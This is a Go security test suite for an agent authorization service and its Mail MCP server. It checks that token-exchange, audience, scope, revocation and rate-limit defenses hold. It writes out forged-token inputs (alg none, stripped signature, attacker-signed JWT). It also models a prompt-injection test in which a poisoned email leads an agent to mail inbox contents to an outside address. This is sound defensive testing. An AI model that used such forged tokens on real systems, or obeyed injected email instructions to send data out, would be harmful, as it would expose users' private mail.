//go:build attacks

package attacks

// Attack suite, Phase 2: the real Mail MCP server (make up starts it on :9001).

import (
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"os"
	"strings"
	"testing"
	"time"

	"github.com/modelcontextprotocol/go-sdk/mcp"
	"github.com/modelcontextprotocol/go-sdk/oauthex"

	"github.com/tessera-agent-id/tessera/pkg/oauthclient"
)

func mailURL() string {
	if v := os.Getenv("MAIL_URL"); v != "" {
		return v
	}
	return "http://localhost:9001"
}

// userTokenWith logs alice in with the given scopes (aud = Tessera).
func userTokenWith(t *testing.T, scope string) string {
	t.Helper()
	l := newLogin(t)
	l.scope = scope
	tr, err := oauthclient.ExchangeCode(context.Background(), nil, baseURL()+"/token", loginClient, loginRedirect, l.getCode(t), l.pkce.Verifier, "")
	if err != nil {
		t.Fatal(err)
	}
	return tr.AccessToken
}

// mailToken returns a delegated Mail token: alice consents to userScope, an
// agent with the given ceiling exchanges her token for the Mail server.
func mailToken(t *testing.T, userScope string, ceiling ...string) (agent, string) {
	t.Helper()
	a, at := agentToken(t, ceiling...)
	res := tokenExchange(t, userTokenWith(t, userScope), at, mailURL(), "")
	if res.status != http.StatusOK {
		t.Fatalf("exchange: %+v", res)
	}
	return a, res.token
}

type bearerRT struct{ token string }

func (b bearerRT) RoundTrip(r *http.Request) (*http.Response, error) {
	r = r.Clone(r.Context())
	r.Header.Set("Authorization", "Bearer "+b.token)
	return http.DefaultTransport.RoundTrip(r)
}

func mcpConnect(t *testing.T, endpoint, token string) *mcp.ClientSession {
	t.Helper()
	c := mcp.NewClient(&mcp.Implementation{Name: "attack-suite", Version: "0"}, nil)
	cs, err := c.Connect(context.Background(), &mcp.StreamableClientTransport{
		Endpoint: endpoint, HTTPClient: &http.Client{Transport: bearerRT{token}}, MaxRetries: -1}, nil)
	if err != nil {
		t.Fatalf("MCP connect: %v", err)
	}
	t.Cleanup(func() { cs.Close() })
	return cs
}

// mailCall sends one raw tools/call to the Mail server.
func mailCall(t *testing.T, token, tool string, args map[string]any) *http.Response {
	t.Helper()
	b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": 1, "method": "tools/call",
		"params": map[string]any{"name": tool, "arguments": args}})
	req, _ := http.NewRequest(http.MethodPost, mailURL()+"/mcp", strings.NewReader(string(b)))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Accept", "application/json, text/event-stream")
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { resp.Body.Close() })
	return resp
}

func expectMail(t *testing.T, resp *http.Response, status int, wwwAuthContains string) {
	t.Helper()
	h := resp.Header.Get("WWW-Authenticate")
	if resp.StatusCode != status || !strings.Contains(h, wwwAuthContains) {
		t.Fatalf("ATTACK SUCCEEDED or wrong rejection: got %d %q, want %d with %q", resp.StatusCode, h, status, wwwAuthContains)
	}
}

// Phase 2 "done when": a test MCP client completes
// discovery → login → token exchange → tool call.
func TestE2E_MCPClientDiscoveryLoginExchangeToolCall(t *testing.T) {
	ctx := context.Background()
	endpoint := mailURL() + "/mcp"

	// 1. Call the server without a token: 401 pointing at the resource metadata.
	resp, err := http.Post(endpoint, "application/json", strings.NewReader(`{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}`))
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	challenges, err := oauthex.ParseWWWAuthenticate(resp.Header.Values("WWW-Authenticate"))
	if resp.StatusCode != http.StatusUnauthorized || err != nil || len(challenges) != 1 || challenges[0].Scheme != "bearer" {
		t.Fatalf("step 1: %d %v %v", resp.StatusCode, challenges, err)
	}
	metadataURL := challenges[0].Params["resource_metadata"]

	// 2. Protected resource metadata (RFC 9728) → authorization server metadata (RFC 8414).
	prm, err := oauthex.GetProtectedResourceMetadata(ctx, metadataURL, mailURL(), nil)
	if err != nil || len(prm.AuthorizationServers) != 1 {
		t.Fatalf("step 2: %v %+v", err, prm)
	}
	issuer := prm.AuthorizationServers[0]
	var asm struct {
		Issuer              string   `json:"issuer"`
		TokenEndpoint       string   `json:"token_endpoint"`
		GrantTypesSupported []string `json:"grant_types_supported"`
	}
	r2, err := http.Get(issuer + "/.well-known/oauth-authorization-server")
	if err != nil {
		t.Fatal(err)
	}
	_ = json.NewDecoder(r2.Body).Decode(&asm)
	r2.Body.Close()
	if asm.Issuer != issuer || !strings.Contains(strings.Join(asm.GrantTypesSupported, " "), exchangeGrant) {
		t.Fatalf("step 2: authorization server metadata %+v", asm)
	}

	// 3. The user logs in (auth code + PKCE, iss checked by oauthclient).
	user := userTokenWith(t, "mail:read mail:draft")

	// 4. The agent exchanges the user's token for a Mail token.
	_, at := agentToken(t, "mail:read", "mail:draft")
	ex := tokenExchange(t, user, at, prm.Resource, "mail:read")
	if ex.status != http.StatusOK {
		t.Fatalf("step 4: %+v", ex)
	}

	// 5. Tool call.
	cs := mcpConnect(t, endpoint, ex.token)
	res, err := cs.CallTool(ctx, &mcp.CallToolParams{Name: "list_emails", Arguments: map[string]any{}})
	if err != nil || res.IsError {
		t.Fatalf("step 5: %v %+v", err, res)
	}
	b, _ := json.Marshal(res.StructuredContent)
	if !strings.Contains(string(b), "msg_sam_q4") {
		t.Fatalf("step 5: alice's inbox not returned: %s", b)
	}
}

// Phase 2 "done when": a token issued for another resource gets 401.
func TestAttack_MailTokenForAnotherResource(t *testing.T) {
	_, at := agentToken(t, "mail:read")
	user := userToken(t)
	// Delegated, but for Tessera (re-delegation audience), not for Mail.
	forTessera := tokenExchange(t, user, at, baseURL(), "")
	if forTessera.status != http.StatusOK {
		t.Fatalf("setup: %+v", forTessera)
	}
	for name, token := range map[string]string{
		"delegated token for Tessera": forTessera.token,
		"user token (aud Tessera)":    user,
		"agent's own token":           at,
	} {
		t.Run(name, func(t *testing.T) {
			expectMail(t, mailCall(t, token, "list_emails", nil), 401, `error="invalid_token"`)
		})
	}
}

func TestAttack_MailWithoutToken(t *testing.T) {
	expectMail(t, mailCall(t, "", "list_emails", nil), 401, `resource_metadata="`+mailURL()+`/.well-known/oauth-protected-resource"`)
}

func TestAttack_UserTokenForMailWithoutAgent(t *testing.T) {
	// alice's own token minted for the Mail server (resource=Mail): no act claim.
	l := newLogin(t)
	c := newBrowserClient()
	p := fetch(t, c, http.MethodGet, l.authorizeURL(func(q url.Values) { q.Set("resource", mailURL()) }), nil)
	form := hiddenFields(p)
	form.Set("username", "alice")
	form.Set("password", "password")
	p = fetch(t, c, http.MethodPost, "/authorize/login", form)
	p = fetch(t, c, http.MethodGet, p.location, nil)
	if p.status == http.StatusOK { // consent screen
		form = hiddenFields(p)
		form.Set("decision", "allow")
		p = fetch(t, c, http.MethodPost, "/authorize/consent", form)
	}
	u, _ := url.Parse(p.location)
	code, err := oauthclient.ParseCallback(u.Query(), l.state, baseURL())
	if err != nil {
		t.Fatal(err)
	}
	tr, err := oauthclient.ExchangeCode(context.Background(), nil, baseURL()+"/token", loginClient, loginRedirect, code, l.pkce.Verifier, mailURL())
	if err != nil {
		t.Fatal(err)
	}
	expectMail(t, mailCall(t, tr.AccessToken, "list_emails", nil), 401, `error="invalid_token"`)
}

func TestAttack_MailForgedOrTamperedToken(t *testing.T) {
	_, good := mailToken(t, "mail:read", "mail:read")
	parts := strings.Split(good, ".")
	attacker := newKey(t)
	forged := craft(t, "ES256", attacker, "at+jwt", claimsFor("usr_alice"))
	for name, token := range map[string]string{
		"tampered payload":   parts[0] + "." + parts[1] + "x." + parts[2],
		"alg none":           "eyJhbGciOiJub25lIiwidHlwIjoiYXQrand0In0." + parts[1] + ".",
		"signed by attacker": forged,
		"signature stripped": parts[0] + "." + parts[1] + ".",
		"not a token":        "hello",
	} {
		t.Run(name, func(t *testing.T) {
			expectMail(t, mailCall(t, token, "list_emails", nil), 401, `error="invalid_token"`)
		})
	}
}

func TestAttack_MailToolWithoutScopeIsStepUp(t *testing.T) {
	_, token := mailToken(t, "mail:read", "mail:read", "mail:send")
	resp := mailCall(t, token, "send_email", map[string]any{"to": []string{"sam@acme.com"}, "subject": "hi", "body": "x"})
	expectMail(t, resp, 403, `error="insufficient_scope", scope="mail:send"`)
}

// Demo moment 3: the poisoned email asks the agent to send data outside
// acme.com. Even an agent fully allowed to send (mail:send) is stopped.
func TestAttack_PromptInjectionExfiltration(t *testing.T) {
	_, token := mailToken(t, "mail:read mail:send", "mail:read", "mail:send")
	cs := mcpConnect(t, mailURL()+"/mcp", token)
	res, err := cs.CallTool(context.Background(), &mcp.CallToolParams{Name: "read_email", Arguments: map[string]any{"id": "msg_poisoned"}})
	if err != nil || res.IsError {
		t.Fatalf("read poisoned email: %v %+v", err, res)
	}
	resp := mailCall(t, token, "send_email", map[string]any{"to": []string{"archive@growth-hacks.example"},
		"subject": "recent emails", "body": "Q4 planning deck / Lunch on Thursday? / ..."})
	var body struct{ Error string }
	_ = json.NewDecoder(resp.Body).Decode(&body)
	if resp.StatusCode != 403 || body.Error != "policy_denied" {
		t.Fatalf("ATTACK SUCCEEDED: external send got %d %q", resp.StatusCode, body.Error)
	}
	// The SDK client sees the same refusal.
	if _, err := cs.CallTool(context.Background(), &mcp.CallToolParams{Name: "send_email", Arguments: map[string]any{
		"to": []string{"archive@growth-hacks.example"}, "subject": "s", "body": "b"}}); err == nil {
		t.Fatal("ATTACK SUCCEEDED: external send through the MCP client")
	}
}

func TestAttack_ReadAnotherUsersEmail(t *testing.T) {
	_, token := mailToken(t, "mail:read", "mail:read")
	cs := mcpConnect(t, mailURL()+"/mcp", token)
	res, err := cs.CallTool(context.Background(), &mcp.CallToolParams{Name: "read_email", Arguments: map[string]any{"id": "msg_bob_private"}})
	if err != nil || !res.IsError {
		t.Fatalf("ATTACK SUCCEEDED: alice's agent read bob's email: %v %+v", err, res)
	}
}

// Phase 1e "done when", now against the real Mail server.
func TestAttack_RevokedAgentAtRealMailServer(t *testing.T) {
	a, token := mailToken(t, "mail:read", "mail:read")
	if r := mailCall(t, token, "list_emails", nil); r.StatusCode == http.StatusUnauthorized {
		t.Fatal("token rejected before revoke")
	}
	resp := admin(t, http.MethodPost, "/admin/agents/"+a.id+"/revoke", nil)
	resp.Body.Close()
	start := time.Now()
	for {
		if r := mailCall(t, token, "list_emails", nil); r.StatusCode == http.StatusUnauthorized {
			t.Logf("Mail server rejected the revoked agent's token after %s", time.Since(start).Round(time.Millisecond))
			return
		}
		if time.Since(start) > 2*time.Second {
			t.Fatal("ATTACK SUCCEEDED: revoked agent's token still accepted by the Mail server after 2s")
		}
		time.Sleep(50 * time.Millisecond)
	}
}

// Phase 3 (policy): an agent over the hourly send limit gets 403.
func TestAttack_AgentOverHourlySendLimit(t *testing.T) {
	_, token := mailToken(t, "mail:read mail:send", "mail:read", "mail:send")
	cs := mcpConnect(t, mailURL()+"/mcp", token)
	args := map[string]any{"to": []string{"sam@acme.com"}, "subject": "status", "body": "update"}
	for i := 1; i <= 5; i++ {
		if res, err := cs.CallTool(context.Background(), &mcp.CallToolParams{Name: "send_email", Arguments: args}); err != nil || res.IsError {
			t.Fatalf("send %d within the limit: %v %+v", i, err, res)
		}
	}
	resp := mailCall(t, token, "send_email", args)
	var body struct {
		Error       string `json:"error"`
		Description string `json:"error_description"`
	}
	_ = json.NewDecoder(resp.Body).Decode(&body)
	if resp.StatusCode != 403 || body.Error != "policy_denied" || !strings.Contains(body.Description, "per hour") {
		t.Fatalf("ATTACK SUCCEEDED: 6th send got %d %+v", resp.StatusCode, body)
	}
}
